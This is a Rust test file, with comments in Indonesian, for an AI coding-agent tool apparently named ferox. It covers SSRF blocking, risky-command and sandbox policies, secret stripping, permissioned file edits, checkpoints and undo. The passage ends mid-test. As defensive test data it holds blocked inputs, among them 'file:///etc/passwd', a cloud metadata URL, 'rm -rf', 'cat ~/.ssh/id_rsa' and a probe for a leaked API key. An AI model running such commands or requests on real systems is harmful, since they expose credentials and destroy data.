//! Integration & unit tests untuk seluruh 4 lapisan DDD `ferox`.

use ferox::application::agent_session::{AgentSession, SessionPorts};
use ferox::application::run_turn::run_turn;
use ferox::application::slash_commands::{dispatch_slash_command, SlashAction, Surface};
use ferox::domain::conversation::message::{
    messages_to_blocks, rollback_failed_turn, ChatMessage, ToolCall, ToolFunction,
};
use ferox::domain::conversation::session::{create_session_id, validate_session_id};
use ferox::domain::conversation::usage::{
    context_pressure, estimate_context_window, estimate_cost, UsageRecord, UsageTracker,
};
use ferox::domain::policy::diff::diff_text;
use ferox::domain::policy::glob::glob_to_regex;
use ferox::domain::policy::html::{html_to_text, parse_duckduckgo_html};
use ferox::domain::policy::security::{
    check_sandbox_policy, evaluate_bash_permission, is_private_host, is_risky_command,
    matches_command_pattern, sanitized_env, validate_url, PermissionDecision, PermissionRules,
};
use ferox::domain::ports::{
    CheckpointPort, ConfigStorePort, EventCallback, FsToolsPort, LlmPort, ProjectContextPort,
    RemoteSkillEntry, SessionRepoPort, ShellRunnerPort, SkillInstallOutcome, SkillRegistryPort,
    SkillRepoPort, TurnEvent, UpdaterPort, UserPreferences, WebClientPort,
};
use ferox::domain::skill::parse_frontmatter;
use ferox::domain::update::{
    extract_expected_sha256, is_newer_version, sha256_hex, UpdateInfo, UpdateOutcome,
};
use ferox::infrastructure::llm::openai_client::OpenAiClient;
use ferox::infrastructure::persistence::file_checkpoint_repo::FileCheckpointStore;
use ferox::infrastructure::tools::fs_tools::StdFsTools;
use ferox::infrastructure::tools::os_sandbox::{
    detect_sandbox_backend, OsShellRunner, SandboxBackend,
};
use anyhow::Result;
use async_trait::async_trait;
use serde_json::{json, Value};
use std::collections::HashMap;
use std::fs;
use std::path::Path;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

#[test]
fn domain_security_and_ssrf_policies() {
    assert!(!is_private_host("fda.gov"));
    assert!(!is_private_host("fdroid.org"));
    assert!(!is_private_host("example.com"));
    assert!(validate_url("https://fdroid.org/app", false).is_ok());

    for bad in [
        "file:///etc/passwd",
        "ftp://example.com/a",
        "http://localhost:3000/",
        "http://127.0.0.1/admin",
        "http://169.254.169.254/latest/meta-data/",
        "http://10.0.0.1/",
        "http://192.168.1.1/",
        "http://172.16.0.5/",
        "http://[::1]/",
        "http://[fc00::1]/",
        "http://[fd12::1]/",
        "http://2130706433/",
    ] {
        assert!(validate_url(bad, false).is_err(), "harus menolak {bad}");
    }

    assert!(is_risky_command("rm -rf /tmp/x"));
    assert!(is_risky_command("git reset --hard HEAD"));
    assert!(is_risky_command("sudo ls"));
    assert!(!is_risky_command("cargo test"));

    assert!(check_sandbox_policy("cat ~/.ssh/id_rsa").is_some());
    assert!(check_sandbox_policy("sudo ls").is_some());
    assert!(check_sandbox_policy("echo ok").is_none());

    let clean = sanitized_env([
        ("PATH", "/usr/bin"),
        ("OPENAI_API_KEY", "sk-secret"),
        ("GITHUB_TOKEN", "ghp_123"),
        ("SAFE_VAR", "ok"),
    ]);
    assert_eq!(clean.get("PATH").map(String::as_str), Some("/usr/bin"));
    assert_eq!(clean.get("SAFE_VAR").map(String::as_str), Some("ok"));
    assert!(!clean.contains_key("OPENAI_API_KEY"));
    assert!(!clean.contains_key("GITHUB_TOKEN"));
}

#[test]
fn domain_parsers_diff_glob_html_usage_session() {
    let d = diff_text("a\nb\nc\n", "a\nB\nc\n", 40).unwrap();
    assert!(d.contains("- b"));
    assert!(d.contains("+ B"));

    let re = glob_to_regex("./src/**/*.rs").unwrap();
    assert!(re.is_match("src/domain/mod.rs"));
    assert!(!re.is_match("tests/foo.rs"));

    let (title, text) = html_to_text(
        "<html><head><title>Judul &amp; Demo</title><style>.a{}</style></head>\
         <body><script>bad()</script><h1>Halo &lt;Rust&gt;</h1><p>Oke &#39;ya&#39;.</p></body></html>",
    );
    assert_eq!(title, "Judul & Demo");
    assert!(!text.contains("bad()"));
    assert!(text.contains("Halo <Rust>"));
    assert!(text.contains("Oke 'ya'."));

    let ddg = parse_duckduckgo_html(
        r#"<a class="result__a" href="//duckduckgo.com/l/?uddg=https%3A%2F%2Frust-lang.org">Rust &amp; Docs</a>
           <div class="result__snippet">Fast <b>language</b>.</div>"#,
        5,
    );
    assert_eq!(ddg.len(), 1);
    assert_eq!(ddg[0].url, "https://rust-lang.org");
    assert_eq!(ddg[0].title, "Rust & Docs");
    assert_eq!(ddg[0].snippet, "Fast language.");

    let (meta, body) = parse_frontmatter("---\nname: demo\ndescription: \"Desc\"\n---\nBody text\n");
    assert_eq!(meta.get("name").map(String::as_str), Some("demo"));
    assert_eq!(meta.get("description").map(String::as_str), Some("Desc"));
    assert_eq!(body.trim(), "Body text");

    assert!(validate_session_id("../evil").is_err());
    assert!(validate_session_id(&create_session_id()).is_ok());

    assert_eq!(estimate_cost("openai/gpt-4o-mini", 1_000_000, 1_000_000), Some(0.75));
    assert_eq!(estimate_cost("deepseek-v4-free", 1000, 1000), Some(0.0));
    assert_eq!(estimate_cost("unknown-custom", 1000, 1000), None);

    let mut tracker = UsageTracker::new();
    tracker.record(
        UsageRecord {
            prompt_tokens: 1000,
            completion_tokens: 500,
            total_tokens: 1500,
            estimated: false,
        },
        "openai/gpt-4o-mini",
    );
    assert_eq!(tracker.total_tokens, 1500);
    assert!(tracker.has_cost);

    let mut msgs = vec![
        ChatMessage::system("sys"),
        ChatMessage::user("t1"),
        ChatMessage::assistant(Some("a1".into()), None),
        ChatMessage::user("t2"),
        ChatMessage::assistant(
            None,
            Some(vec![ToolCall {
                id: "c1".into(),
                call_type: "function".into(),
                function: ToolFunction {
                    name: "list_dir".into(),
                    arguments: "{\"path\":\".\"}".into(),
                },
            }]),
        ),
        ChatMessage::tool("c1", "d src"),
    ];
    let blocks = messages_to_blocks(&msgs);
    assert_eq!(blocks.len(), 4);
    rollback_failed_turn(&mut msgs);
    assert_eq!(msgs.len(), 3);
}

#[test]
fn openai_payload_parser_handles_noise_and_errors() {
    let noisy = r#"{"choices":[{"message":{"role":"assistant","content":"ok"}}],"usage":{"prompt_tokens":10,"completion_tokens":5,"total_tokens":15}} data: [DONE]"#;
    let (msg, _, usage) = OpenAiClient::parse_chat_payload(noisy).unwrap();
    assert_eq!(msg.content.as_deref(), Some("ok"));
    assert_eq!(usage.unwrap().total_tokens, 15);

    let err_200 = r#"{"error":{"message":"quota exceeded"}}"#;
    let err = OpenAiClient::parse_chat_payload(err_200).unwrap_err();
    assert!(err.to_string().contains("quota exceeded"));
}

#[tokio::test]
async fn fs_tools_and_checkpoint_undo() {
    let tmp = std::env::temp_dir().join(format!("ferox-fs-{}", create_session_id()));
    fs::create_dir_all(&tmp).unwrap();
    let fs_tools = StdFsTools;

    let mut always_yes = |_: String| Box::pin(async { true }) as std::pin::Pin<Box<dyn std::future::Future<Output = bool> + Send>>;

    // write_file nested dir
    let w = fs_tools
        .write_file(
            &json!({"path": "a/b/demo.js", "content": "const x = \"100\";\n"}),
            &tmp,
            ferox::domain::policy::security::PermissionMode::Supervised,
            &mut always_yes,
            None,
        )
        .await
        .unwrap();
    assert!(w.starts_with("wrote a/b/demo.js"));

    // Regresi: file BARU di luar cwd wajib konfirmasi (tidak boleh ditulis diam-diam).
    let outside = std::env::temp_dir().join(format!("ferox-outside-{}", create_session_id()));
    let mut always_no = |_: String| Box::pin(async { false }) as std::pin::Pin<Box<dyn std::future::Future<Output = bool> + Send>>;
    let denied = fs_tools
        .write_file(
            &json!({"path": outside.join("evil.txt").to_string_lossy(), "content": "pwn"}),
            &tmp,
            ferox::domain::policy::security::PermissionMode::Supervised,
            &mut always_no,
            None,
        )
        .await
        .unwrap();
    assert!(denied.contains("CANCELLED"), "denied={denied}");
    assert!(!outside.join("evil.txt").exists(), "file luar cwd tidak boleh tercipta tanpa izin");
    let allowed = fs_tools
        .write_file(
            &json!({"path": outside.join("ok.txt").to_string_lossy(), "content": "fine"}),
            &tmp,
            ferox::domain::policy::security::PermissionMode::Supervised,
            &mut always_yes,
            None,
        )
        .await
        .unwrap();
    assert!(allowed.starts_with("wrote"), "allowed={allowed}");
    let _ = fs::remove_dir_all(&outside);

    // Regresi: AutoAcceptEdits melewati dialog edit/timpa dalam cwd, TAPI
    // rail luar-cwd tetap menanya; hanya FullAccess yang melewati semuanya.
    let auto_edit = ferox::domain::policy::security::PermissionMode::AutoAcceptEdits;
    let full = ferox::domain::policy::security::PermissionMode::FullAccess;
    let supervised = ferox::domain::policy::security::PermissionMode::Supervised;
    let ed_auto = fs_tools
        .edit_file(
            &json!({"path": "a/b/demo.js", "old_string": "\"100\"", "new_string": "\"200\""}),
            &tmp,
            auto_edit,
            &mut always_no,
            None,
        )
        .await
        .unwrap();
    assert!(ed_auto.contains("edited"), "auto-edit harus tanpa dialog: {ed_auto}");
    let ed_sup = fs_tools
        .edit_file(
            &json!({"path": "a/b/demo.js", "old_string": "\"200\"", "new_string": "\"300\""}),
            &tmp,
            supervised,
            &mut always_no,
            None,
        )
        .await
        .unwrap();
    assert!(ed_sup.contains("CANCELLED"), "supervised tetap menanya: {ed_sup}");
    let outside_auto = fs_tools
        .write_file(
            &json!({"path": outside.join("still-ask.txt").to_string_lossy(), "content": "x"}),
            &tmp,
            auto_edit,
            &mut always_no,
            None,
        )
        .await
        .unwrap();
    assert!(outside_auto.contains("CANCELLED"), "rail luar-cwd bertahan di auto-edit: {outside_auto}");
    let outside_full = fs_tools
        .write_file(
            &json!({"path": outside.join("full-ok.txt").to_string_lossy(), "content": "x"}),
            &tmp,
            full,
            &mut always_no,
            None,
        )
        .await
        .unwrap();
    assert!(outside_full.starts_with("wrote"), "full access tanpa prompt: {outside_full}");
    let _ = fs::remove_dir_all(&outside);
    // Pulihkan konten asli agar alur checkpoint/undo berikutnya tetap konsisten.
    let restore = fs_tools
        .edit_file(
            &json!({"path": "a/b/demo.js", "old_string": "\"200\"", "new_string": "\"100\""}),
            &tmp,
            auto_edit,
            &mut always_no,
            None,
        )
        .await
        .unwrap();
    assert!(restore.contains("edited"), "restore={restore}");

    // edit_file preserves $&, $$, $1, $' literally & rejects empty old_string
    let bad = fs_tools
        .edit_file(
            &json!({"path": "a/b/demo.js", "old_string": "", "new_string": "x"}),
            &tmp,
            ferox::domain::policy::security::PermissionMode::Supervised,
            &mut always_yes,
            None,
        )
        .await
        .unwrap();
    assert!(bad.contains("ERROR: old_string must be a non-empty string"));

    // Checkpoint snapshot before edit (terisolasi di direktori temp, tidak mengotori ~/.config/ferox)
    let mut cp = FileCheckpointStore::with_dir(&create_session_id(), tmp.join("checkpoints"));
    let mut convo = vec![ChatMessage::system("sys")];
    cp.begin_turn("edit demo", convo.len());
    convo.push(ChatMessage::user("edit"));
    let mut capture = |p: &Path| cp.capture_file(p);
    fs_tools
        .edit_file(
            &json!({"path": "a/b/demo.js", "old_string": "\"100\"", "new_string": "\"$$100 $& $1 $'\""}),
            &tmp,
            ferox::domain::policy::security::PermissionMode::Supervised,
            &mut always_yes,
            Some(&mut capture),
        )
        .await
        .unwrap();
    assert!(cp.commit_turn());

    assert_eq!(
        fs::read_to_string(tmp.join("a/b/demo.js")).unwrap(),
        "const x = \"$$100 $& $1 $'\";\n"
    );

    // glob & grep
    let g = fs_tools.glob(&json!({"pattern": "./a/**/*.js"}), &tmp).unwrap();
    assert_eq!(g, "a/b/demo.js");
    let gr = fs_tools
        .grep(&json!({"pattern": "const x", "path": "a/b/demo.js"}), &tmp)
        .unwrap();
    assert!(gr.starts_with("a/b/demo.js:1:"));

    // undo restores original file & rewinds messages
    let undo = cp.undo(None, &mut convo);
    assert!(undo.ok);
    assert_eq!(convo.len(), 1);
    assert_eq!(
        fs::read_to_string(tmp.join("a/b/demo.js")).unwrap(),
        "const x = \"100\";\n"
    );

    let _ = fs::remove_dir_all(&tmp);
}

#[tokio::test]
async fn os_sandbox_streaming_timeout_and_seatbelt() {
    let work = std::env::temp_dir().join(format!("ferox-sb-work-{}", create_session_id()));
    let outside = std::env::temp_dir().join(format!("ferox-sb-out-{}", create_session_id()));
    fs::create_dir_all(&work).unwrap();
    fs::create_dir_all(&outside).unwrap();

    let shell = OsShellRunner;

    // 1. Live streaming output
    let mut chunks = Vec::new();
    let mut on_out = |s: String| chunks.push(s);
    let out = shell
        .exec_direct("echo line1 && echo line2", &work, 5_000, 64 * 1024, Some(&mut on_out))
        .await;
    assert!(out.contains("line1"));
    assert!(chunks.join("").contains("line2"));

    // 2. Process-group/tree timeout kills long command quickly (Unix & Windows)
    let t0 = Instant::now();
    #[cfg(windows)]
    let sleep_cmd = "ping -n 30 127.0.0.1 >nul";
    #[cfg(not(windows))]
    let sleep_cmd = "sleep 30";
    let timed = shell.exec_direct(sleep_cmd, &work, 300, 64 * 1024, None).await;
    assert!(timed.contains("timed out"));
    assert!(t0.elapsed() < Duration::from_secs(4));

    // 3. Sandbox blocks writing outside cwd (on macOS Seatbelt / Linux bwrap) and strips secrets
    std::env::set_var("OPENAI_API_KEY", "sk-should-not-leak");
    let inside_file = work.join("ok.txt");
    #[cfg(windows)]
    let secret_check_cmd = format!(
        "echo ok>\"{}\" && if defined OPENAI_API_KEY (echo KEY=LEAK) else (echo KEY=)",
        inside_file.display()
    );
    #[cfg(not(windows))]
    let secret_check_cmd = format!(
        "echo ok > \"{}\" && echo KEY=$OPENAI_API_KEY",
        inside_file.display()
    );
    let r_in = shell
        .exec_sandboxed(&secret_check_cmd, &work, 5_000, 64 * 1024, None)
        .await;
    assert_eq!(
        fs::read_to_string(&inside_file)
            .unwrap_or_else(|e| panic!("file {} tidak dibuat: {e}; output={r_in}", inside_file.display()))
            .trim(),
        "ok"
    );
    assert!(r_in.lines().any(|l| l.trim() == "KEY="), "env secret leaked: {r_in}");

    let backend = detect_sandbox_backend();
    if matches!(backend, SandboxBackend::MacosSeatbelt | SandboxBackend::LinuxBwrap) {
        let escape_file = outside.join("escape.txt");
        let _ = shell
            .exec_sandboxed(
                &format!("echo escaped > \"{}\"", escape_file.display()),
                &work,
                5_000,
                64 * 1024,
                None,
            )
            .await;
        assert!(!escape_file.exists(), "sandbox {backend:?} harus memblokir tulis di luar cwd");
    }

    // 4. Direktori kerja yang sudah terhapus → pesan jelas, command TIDAK dijalankan (bukan `os error 2`)
    let gone = std::env::temp_dir().join(format!("ferox-gone-{}", create_session_id()));
    let msg = shell
        .exec_direct("echo should-not-run", &gone, 5_000, 64 * 1024, None)
        .await;
    assert!(msg.contains("no longer exists"), "pesan cwd hilang tidak jelas: {msg}");
    assert!(!msg.contains("should-not-run"));
    let msg_sb = shell
        .exec_sandboxed("echo should-not-run", &gone, 5_000, 64 * 1024, None)
        .await;
    assert!(msg_sb.contains("no longer exists"), "sandbox: {msg_sb}");

    // 5. System prompt memuat path workspace & aturan membuat proyek DI DALAM workspace + /cd pindah workspace
    let rules = ferox::application::build_system_prompt::workspace_rules(&work);
    assert!(rules.contains(&work.display().to_string()));
    assert!(rules.contains("INSIDE the working directory"));
    assert!(rules.contains("does NOT persist"));
    let resolved_sub = StdFsTools.resolve_dir(&work, ".").unwrap();
    assert!(resolved_sub.is_dir());
    assert!(StdFsTools.resolve_dir(&work, "tidak-ada-folder-xyz").is_err());

    let _ = fs::remove_dir_all(&work);
    let _ = fs::remove_dir_all(&outside);
}

// ── In-memory Dependency Inversion test untuk AgentSession + run_turn + slash_commands ──

struct StubLlm(Mutex<String>);

/// LLM stub yang selalu gagal 429 dengan info reset limit (untuk auto-resume).
struct StubLimitLlm {
    reset_at: i64,
}
#[async_trait]
impl ferox::domain::ports::LlmPort for StubLimitLlm {
    fn base_url(&self) -> &str {
        "stub://limit"
    }
    fn model(&self) -> String {
        "limit-model".into()
    }
    fn set_model(&self, _: String) {}
    async fn chat(
        &self,
        _: &[ChatMessage],
        _: Option<&[Value]>,
        _: bool,
        _: Option<ferox::domain::ports::EventCallback<'_>>,
    ) -> Result<(ChatMessage, ferox::domain::conversation::usage::UsageRecord)> {
        Err(anyhow::anyhow!("LLM API 429: usage limit reached"))
    }
    async fn fetch_models(&self, _: Option<&str>) -> Result<Vec<String>> {
        Ok(vec![])
    }
    fn last_usage_limit_reset(&self) -> Option<i64> {
        Some(self.reset_at)
    }
}

struct StubLlmFactory;
#[async_trait]
impl ferox::domain::ports::LlmFactoryPort for StubLlmFactory {
    async fn create(
        &self,
        _provider: Option<String>,
        _model: Option<String>,
    ) -> Result<Arc<dyn LlmPort>> {
        Ok(Arc::new(StubLlm(Mutex::new("stub-delegate".into()))))
    }
}

#[async_trait]
impl LlmPort for StubLlm {
    fn base_url(&self) -> &str { "memory://stub" }
    fn model(&self) -> String { self.0.lock().unwrap().clone() }
    fn set_model(&self, m: String) { *self.0.lock().unwrap() = m; }
    async fn chat(
        &self,
        msgs: &[ChatMessage],
        _tools: Option<&[Value]>,
        _stream: bool,
        mut on_event: Option<EventCallback<'_>>,
    ) -> Result<(ChatMessage, UsageRecord)> {
        let u = UsageRecord {
            prompt_tokens: 100,
            completion_tokens: 20,
            total_tokens: 120,
            estimated: false,
        };
        if msgs.last().map(|m| m.role.as_str()) == Some("tool") {
            let text = format!("final: {}", msgs.last().unwrap().content.as_deref().unwrap_or(""));
            if let Some(cb) = on_event.as_mut() {
                cb(TurnEvent::ContentDelta(text.clone()));
            }
            return Ok((ChatMessage::assistant(Some(text), None), u));
        }
        Ok((
            ChatMessage::assistant(
                None,
                Some(vec![ToolCall {
                    id: String::new(), // uji fallback call.id
                    call_type: "function".into(),
                    function: ToolFunction {
                        name: "read_file".into(),
                        arguments: "{\"path\":\"a.txt\"}".into(),
                    },
                }]),
            ),
            u,
        ))
    }
    async fn fetch_models(&self, _filter: Option<&str>) -> Result<Vec<String>> {
        Ok(vec!["openai/gpt-4o".into()])
    }
}

struct MemSessions(Mutex<HashMap<String, ferox::domain::conversation::session::SessionRecord>>);
impl SessionRepoPort for MemSessions {
    fn save(&self, r: &ferox::domain::conversation::session::SessionRecord) -> Result<String> {
        self.0.lock().unwrap().insert(r.id.clone(), r.clone());
        Ok(r.id.clone())
    }
    fn list(&self, _cwd: Option<&str>, _limit: usize) -> Vec<ferox::domain::conversation::session::SessionSummary> {
        vec![]
    }
    fn load(&self, reference: &str) -> Option<ferox::domain::conversation::session::SessionRecord> {
        self.0.lock().unwrap().get(reference).cloned()
    }
}

struct StubSkills;
impl SkillRepoPort for StubSkills {
    fn discover(&self, _cwd: &Path) -> Vec<ferox::domain::skill::SkillInfo> { vec![] }
    fn load(&self, _cwd: &Path, _name: &str) -> Option<String> { None }
}
struct StubSkillRegistry;
#[async_trait]
impl SkillRegistryPort for StubSkillRegistry {
    async fn search(&self, query: &str, _limit: usize) -> Result<Vec<RemoteSkillEntry>> {
        Ok(vec![RemoteSkillEntry {
            id: format!("vercel-labs/agent-skills/{query}-best-practices"),
            source: "vercel-labs/agent-skills".into(),
            skill_id: format!("{query}-best-practices"),
            name: format!("{query}-best-practices"),
            installs: 120_000,
        }])
    }
    async fn install(&self, spec: &str, _cwd: &Path, _global: bool) -> Result<SkillInstallOutcome> {
        Ok(SkillInstallOutcome {
            installed: vec![spec.to_string()],
            target_dir: ".agents/skills".into(),
        })
    }
    fn remove(&self, _name: &str, _cwd: &Path, _global: bool) -> Result<bool> {
        Ok(true)
    }
}
struct StubCtx;
impl ProjectContextPort for StubCtx {
    fn load_context(&self, _cwd: &Path) -> String { "Aturan virtual".into() }
}
struct StubFs;
#[async_trait]
impl FsToolsPort for StubFs {
    fn read_file(&self, args: &Value, _cwd: &Path) -> Result<String> {
        Ok(format!("isi({})", args["path"].as_str().unwrap_or("")))
    }
    async fn write_file(&self, _: &Value, _: &Path, _: ferox::domain::policy::security::PermissionMode, _: ferox::domain::ports::ConfirmFn<'_>, _: Option<ferox::domain::ports::BeforeWriteFn<'_>>) -> Result<String> { Ok("ok".into()) }
    async fn edit_file(&self, _: &Value, _: &Path, _: ferox::domain::policy::security::PermissionMode, _: ferox::domain::ports::ConfirmFn<'_>, _: Option<ferox::domain::ports::BeforeWriteFn<'_>>) -> Result<String> { Ok("ok".into()) }
    fn list_dir(&self, _: &Value, _: &Path) -> Result<String> { Ok("ok".into()) }
    fn glob(&self, _: &Value, _: &Path) -> Result<String> { Ok("ok".into()) }
    fn grep(&self, _: &Value, _: &Path) -> Result<String> { Ok("ok".into()) }
}
struct StubShell;
#[async_trait]
impl ShellRunnerPort for StubShell {
    async fn exec_direct(&self, _: &str, _: &Path, _: u64, _: usize, _: Option<ferox::domain::ports::OutputFn<'_>>) -> String { "ok".into() }
    async fn exec_sandboxed(&self, _: &str, _: &Path, _: u64, _: usize, _: Option<ferox::domain::ports::OutputFn<'_>>) -> String { "ok".into() }
    fn format_sandbox_status(&self, enabled: bool) -> String { format!("sb={enabled}") }
}
struct StubWeb;
#[async_trait]
impl WebClientPort for StubWeb {
    async fn fetch(&self, _: &str, _: usize, _: bool) -> String { "ok".into() }
    async fn search(&self, _: &str, _: usize, _: bool) -> String { "ok".into() }
}
struct StubConfig {
    prefs: Mutex<UserPreferences>,
    pending: Mutex<Option<ferox::domain::ports::PendingResume>>,
    schedules: Mutex<Vec<ferox::domain::schedule::ScheduleTask>>,
}
impl StubConfig {
    fn new() -> Self {
        Self {
            prefs: Mutex::new(UserPreferences::default()),
            pending: Mutex::new(None),
            schedules: Mutex::new(Vec::new()),
        }
    }
}
impl ConfigStorePort for StubConfig {
    fn load_preferences(&self) -> UserPreferences {
        self.prefs.lock().unwrap().clone()
    }
    fn save_preferences(&self, prefs: &UserPreferences) {
        *self.prefs.lock().unwrap() = prefs.clone();
    }
    fn load_permissions(&self, _cwd: &Path) -> PermissionRules {
        PermissionRules::default()
    }
    fn load_history(&self) -> Vec<String> {
        Vec::new()
    }
    fn append_history(&self, _entry: &str) {}
    fn load_pending_resume(&self) -> Option<ferox::domain::ports::PendingResume> {
        self.pending.lock().unwrap().clone()
    }
    fn save_pending_resume(&self, pending: &Option<ferox::domain::ports::PendingResume>) {
        *self.pending.lock().unwrap() = pending.clone();
    }
    fn load_schedules(&self) -> Vec<ferox::domain::schedule::ScheduleTask> {
        self.schedules.lock().unwrap().clone()
    }
    fn save_schedules(&self, tasks: &[ferox::domain::schedule::ScheduleTask]) {
        *self.schedules.lock().unwrap() = tasks.to_vec();
    }
}
struct StubUpdater;
struct StubWorktree;
#[async_trait]
impl ferox::domain::ports::WorktreePort for StubWorktree {
    async fn create(&self, _session_id: &str, _repo_cwd: &Path) -> Result<std::path::PathBuf> {
        Ok(std::path::PathBuf::from("/virtual/.ferox-wt"))
    }
    async fn list(&self, _repo_cwd: &Path) -> Result<Vec<ferox::domain::ports::WorktreeInfo>> {
        Ok(vec![])
    }
    async fn remove(&self, _path: &Path) -> Result<String> {
        Ok("ok".into())
    }
    async fn prune(&self, _repo_cwd: &Path) -> Result<String> {
        Ok(String::new())
    }
}
#[async_trait]
impl UpdaterPort for StubUpdater {
    async fn check_update(&self, _force: bool) -> Result<Option<UpdateInfo>> {
        Ok(Some(UpdateInfo {
            current_version: "0.2.3".into(),
            latest_version: "9.9.9".into(),
            tag_name: "v9.9.9".into(),
            release_url: "https://github.com/FAJRIAG/ferox/releases/tag/v9.9.9".into(),
        }))
    }
    async fn self_update(&self) -> Result<UpdateOutcome> {
        Ok(UpdateOutcome {
            updated: true,
            from_version: "0.2.3".into(),
            to_version: "9.9.9".into(),
            binary_path: "/tmp/ferox".into(),
            message: "✓ Berhasil memperbarui ferox v0.2.3 → v9.9.9".into(),
        })
    }
}

#[tokio::test]
async fn application_in_memory_di_turn_and_slash_commands() {
    let sessions = Arc::new(MemSessions(Mutex::new(HashMap::new())));
    let cfg = Arc::new(StubConfig::new());
    let mut session = AgentSession::new(
        Arc::new(StubLlm(Mutex::new("openai/gpt-4o-mini".into()))),
        "/virtual".into(),
        false,
        SessionPorts {
            sessions: sessions.clone(),
            skills: Arc::new(StubSkills),
            skill_registry: Arc::new(StubSkillRegistry),
            project_context: Arc::new(StubCtx),
            fs_tools: Arc::new(StubFs),
            shell: Arc::new(StubShell),
            web: Arc::new(StubWeb),
            config: cfg.clone(),
            updater: Arc::new(StubUpdater),
            worktrees: Arc::new(StubWorktree),
            llm_factory: Arc::new(StubLlmFactory),
        },
        None,
        None,
    );
    assert!(session.messages[0].content.as_deref().unwrap().contains("Aturan virtual"));

    let mut confirm = |_: String| Box::pin(async { true }) as std::pin::Pin<Box<dyn std::future::Future<Output = bool> + Send>>;
    let mut saw_final = String::new();
    let mut on_ev = |ev: TurnEvent| {
        if let TurnEvent::ContentDelta(t) = ev {
            saw_final.push_str(&t);
        }
    };
    let out = run_turn(&mut session, "baca a.txt", true, true, &mut confirm, &mut on_ev)
        .await
        .unwrap();
    assert!(out.converged);
    assert_eq!(saw_final, "final: isi(a.txt)");
    assert_eq!(session.usage.total_tokens, 240);
    assert_eq!(sessions.0.lock().unwrap().len(), 1);

    match dispatch_slash_command(&mut session, "/stats", Surface::Repl).await {
        SlashAction::Message { output, .. } => assert!(output.contains("240")),
        other => panic!("expected stats message, got {other:?}"),
    }
    match dispatch_slash_command(&mut session, "/sandbox on", Surface::Repl).await {
        SlashAction::SandboxChanged { output } => assert_eq!(output, "sb=true"),
        other => panic!("expected sandbox changed, got {other:?}"),
    }
    assert!(matches!(
        dispatch_slash_command(&mut session, "/q", Surface::Tui).await,
        SlashAction::Exit
    ));

    // Verifikasi katalog & filter slash command autocomplete popup
    use ferox::application::slash_commands::{filter_slash_commands, SLASH_COMMANDS};
    assert_eq!(filter_slash_commands("/").len(), SLASH_COMMANDS.len());
    assert!(filter_slash_commands("hello").is_empty());
    assert!(filter_slash_commands("/model flash").is_empty());
    let mo = filter_slash_commands("/mo");
    assert_eq!(mo[0].name, "/model");
    let ch = filter_slash_commands("/ch");
    assert_eq!(ch[0].name, "/checkpoints");
    assert_eq!(filter_slash_commands("/di")[0].name, "/diff");
    assert!(filter_slash_commands("/co").iter().any(|s| s.name == "/copy"));
    assert_eq!(cfg.load_preferences().sandbox, Some(true));
}

#[tokio::test]
async fn git_checkpoint_roundtrip_undo_and_restore() {
    use ferox::domain::ports::CheckpointPort;
    use ferox::infrastructure::persistence::git_checkpoint_repo::GitCheckpointStore;
    use std::process::Command as PCommand;

    let repo = std::env::temp_dir().join(format!("ferox-cp-repo-{}", std::process::id()));
    let _ = fs::remove_dir_all(&repo);
    fs::create_dir_all(&repo).unwrap();
    let run = |args: &[&str]| {
        let out = PCommand::new("git").arg("-C").arg(&repo).args(args).output().unwrap();
        assert!(out.status.success(), "git {args:?} gagal: {}", String::from_utf8_lossy(&out.stderr));
    };
    run(&["init", "-q"]);
    run(&["config", "user.email", "t@t"]);
    run(&["config", "user.name", "t"]);
    fs::write(repo.join("base.txt"), "base").unwrap();
    run(&["add", "."]);
    run(&["commit", "-qm", "init"]);
    // Commit baseline agar working tree bersih (checkpoint refs tidak menambah commit branch).
    let base_head = String::from_utf8(
        PCommand::new("git").arg("-C").arg(&repo).args(["rev-parse", "HEAD"]).output().unwrap().stdout,
    )
    .unwrap()
    .trim()
    .to_string();

    let mut cp = GitCheckpointStore::new("cp-test-session", repo.clone());
    // Turn 1: edit base.txt → checkpoint menangkap isi SEBELUM edit.
    cp.begin_turn("edit base", 3);
    cp.capture_file(&repo.join("base.txt"));
    fs::write(repo.join("base.txt"), "diubah agent").unwrap();
    // file BARU: capture dilakukan SEBELUM file ditulis (sama dengan alur
    // on_before_write nyata) → saat undo file ini harus terhapus.
    cp.capture_file(&repo.join("baru.txt"));
    fs::write(repo.join("baru.txt"), "file baru").unwrap();
    assert!(cp.commit_turn());

    // Hidden refs tidak menambah commit di branch user.
    let head_now = String::from_utf8(
        PCommand::new("git").arg("-C").arg(&repo).args(["rev-parse", "HEAD"]).output().unwrap().stdout,
    )
    .unwrap()
    .trim()
    .to_string();
    assert_eq!(base_head, head_now, "HEAD branch user tidak boleh berubah");

    // Undo → base.txt kembali "base", baru.txt terhapus, pesan terpangkas ke convo_len.
    let mut messages = vec![
        ChatMessage::system("sys"),
        ChatMessage::user("u1"),
        ChatMessage::assistant(Some("a1".to_string()), None),
        ChatMessage::user("u2"),
    ];
    let out = cp.undo(None, &mut messages);
    assert!(out.ok, "undo gagal: {}", out.reason);
    assert_eq!(fs::read_to_string(repo.join("base.txt")).unwrap(), "base");
    assert!(!repo.join("baru.txt").exists(), "file baru harus terhapus saat undo");
    assert_eq!(messages.len(), 3, "convo dipangkas ke convo_length checkpoint");
    assert!(out.restored.iter().any(|f| f.ends_with("base.txt")));
    assert!(out.deleted.iter().any(|f| f.ends_with("baru.txt")));

    // Ref checkpoint sudah dikonsumsi → daftar kosong.
    assert!(cp.list_summaries(&repo).is_empty());
    // Undo lagi tanpa checkpoint → gagal dengan pesan jelas.
    let out2 = cp.undo(None, &mut messages);
    assert!(!out2.ok);

    let _ = fs::remove_dir_all(&repo);
}

#[tokio::test]
async fn worktree_create_list_remove_roundtrip() {
    use ferox::domain::ports::WorktreePort;
    use ferox::infrastructure::tools::git_worktree::GitWorktree;
    let repo = std::env::temp_dir().join(format!("ferox-wt-repo-{}", std::process::id()));
    let _ = fs::remove_dir_all(&repo);
    fs::create_dir_all(&repo).unwrap();
    let run = |args: &[&str]| {
        let out = std::process::Command::new("git")
            .arg("-C")
            .arg(&repo)
            .args(args)
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "git {:?} gagal: {}",
            args,
            String::from_utf8_lossy(&out.stderr)
        );
    };
    run(&["init", "-q"]);
    run(&["config", "user.email", "t@t"]);
    run(&["config", "user.name", "t"]);
    fs::write(repo.join("a.txt"), "hi").unwrap();
    run(&["add", "."]);
    run(&["commit", "-qm", "init"]);

    let wt = GitWorktree;
    let sid = format!("wt{}test", std::process::id());
    let path = wt.create(&sid, &repo).await.unwrap();
